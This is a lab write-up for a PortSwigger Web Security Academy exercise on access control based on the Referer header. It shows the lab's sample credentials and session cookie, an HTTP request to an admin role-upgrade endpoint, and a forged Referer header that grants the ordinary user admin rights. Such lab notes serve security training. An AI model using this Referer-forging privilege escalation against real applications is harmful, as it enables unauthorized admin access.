---
title: "Access Control Based on the Referer Header | PortSwigger"
description: >-
  Access Control Based on the Referer Header notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: user-lock
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Access Control Based on the Referer Header

### Referer-based Access Control

{% embed URL="https://portswigger.net/web-security/access-control/lab-referer-based-access-control" %}

This lab applies a access control to administration features based on the header **Referer**. /
You can first explore the administration panel by connecting with **administrator:admin** credentials.

To solve the lab, you need to log in with user **wiener:peter** and use the wrong validation of the Referer to get an admin role.

#### **1. Context**

* Session cookie for _wiener_

```bash
cIA2AyZn2GhizvLK7VR8SUCMcdezZcFl
```

* When attempting to change roles without additional header, the application refuses access:

```http
GET /admin-roles?username=wiener&action=upgrade HTTP/2
Host: 0a19008c034b40de834b14e0009a0062.web-security-academy.net
Cookie: session=cIA2AyZn2GhizvLK7VR8SUCMcdezZcFl
```

<figure><img src="../../.gitbook/assets/{4FB731A4-75CC-41AA-9204-B4FCA7BD97AB}.png" alt=""><figcaption></figcaption></figure>

The answer indicates that the user does not have the necessary rights.

#### **2. Bypassing the Referer Check**

If one adds a header **Referer** pointing to a legitimate admin page, the application accepts the operation

```bash
Referer: https://0a19008c034b40de834b14e0009a0062.web-security-academy.net/admin
```

With this added header, promotion of  wiener  becomes possible and admin access is obtained.

<figure><img src="../../.gitbook/assets/{D7334A97-937F-4269-BDA5-FFCF078F35E0}.png" alt=""><figcaption></figcaption></figure>
